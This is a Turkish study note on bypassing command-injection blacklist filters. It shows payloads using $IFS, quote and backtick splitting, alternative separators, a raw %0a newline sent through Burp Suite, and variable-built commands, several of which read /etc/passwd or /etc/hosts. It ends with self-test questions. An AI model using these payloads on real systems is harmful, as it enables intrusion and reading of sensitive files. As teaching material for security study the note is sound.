# Command Injection: Filtre Atlatma Teknikleri

> **Tek cümlede:** Filtreler genelde **belirli karakterleri veya kelimeleri** arar; komutun anlamını bozmadan o parçayı gizlemek filtreyi atlatır.

## 1. Boşluk karakteri engelli → `$IFS`

`$IFS` (Internal Field Separator), shell'in kelimeleri ayırırken kullandığı değişkendir; varsayılan değeri boşluktur.

```bash
ls${IFS}/etc/passwd
```

## 2. Kelime engelli → tırnaklarla böl

Shell, bitişik tırnak parçalarını **birleştirip tek kelime** olarak okur; filtre ise bütün kelimeyi aramaktadır.

```bash
w'h'o'am'i      # tek tırnak
w"h"o"am"i      # çift tırnak
wh``oami        # backtick (boş komut çıktısı araya girer)
```

## 3. Kelime engelli → `$()` veya backtick ile böl

Araya boş/çıktı üreten bir alt komut eklenir; shell bunu aynı komut olarak birleştirir, filtre ise eşleşme bulamaz.

```bash
who$()ami
who`echo am`i
```

## 4. Ayırıcı engelli → başka ayırıcı dene

| Filtrelenen | Alternatif |
|---|---|
| `&&` | `;` |
| `;` | `\|\|` |

```bash
google.com ; cat /etc/passwd
|| cat /etc/passwd
```

## 5. Teknikleri birleştirmek

Gerçek filtreler genelde **birden fazla** karakteri/kelimeyi birden engeller (kara liste). O zaman teknikler üst üste uygulanır.

**Yöntem:** Önce ayırıcıyı dene, sonra komut adını, en son boşluğu — hangisi engellendiğini tek tek anla.

| Filtre | Payload |
|---|---|
| `&`, `\|`, boşluk, `ls` | `google.com;l"s"${IFS}-la` |
| boşluk, `head`, `etc` | `google.com;h'e'ad${IFS}-n${IFS}3${IFS}/e't'c/hosts` |
| `;`, `&`, `\|` (ayırıcı kalmamış) | `google.com%0aw"h"o"am"i` (yeni satır = `%0a`) |
| komut adları + tırnak | `google.com;a=wh;b=oami;$a$b` (değişkenle kur) |

### Yeni satır (`%0a`) özel durumu
- Yeni satır da bir komut ayırıcıdır.
- Form alanına doğrudan yazılırsa tarayıcı `%` karakterini kodlayıp `%250a` gönderir — bu işe yaramaz.
- Bu yüzden istek **Burp Suite gibi bir araçla** düzenlenerek `%0a` ham haliyle gönderilmelidir.

### Değişkenle kurma özel durumu
`a=wh;b=oami;$a$b` → shell önce `a` ve `b` değişkenlerini tanımlar, sonra `$a$b` ifadesi `whoami` olarak **genişler**. Filtre, komutu "whoami" olarak hiç görmez.

> **Belgede olmayan ek notlar:**
> - `$IFS` bazı filtrelerde de engellenirse `<` veya tab karakteri (`$'\t'`) boşluk yerine denenebilir.
> - Bu teknikler **whitelisting**'e karşı whitelisting'in kendisini değil, zayıf **blacklisting**'i hedef alır. Doğru çözüm filtre eklemek değil, shell komutunu hiç çağırmamaktır.

## 6. Kendini yokla
1. `cat` kelimesi engelliyse, 2. tekniği kullanarak kendi payload'ını yaz.
2. `l"s"${IFS}-la` payload'ında shell önce neyi birleştirir, sonra neyi ayırır? Sırayı anlat.
3. `;`, `&`, `|` ve boşluk birlikte engellenmişse, elinde hangi teknik(ler) kalır?
4. Bu filtre atlatma tekniklerinin hepsi aslında aynı bir fikri farklı şekillerde uyguluyor. O ortak fikir ne?
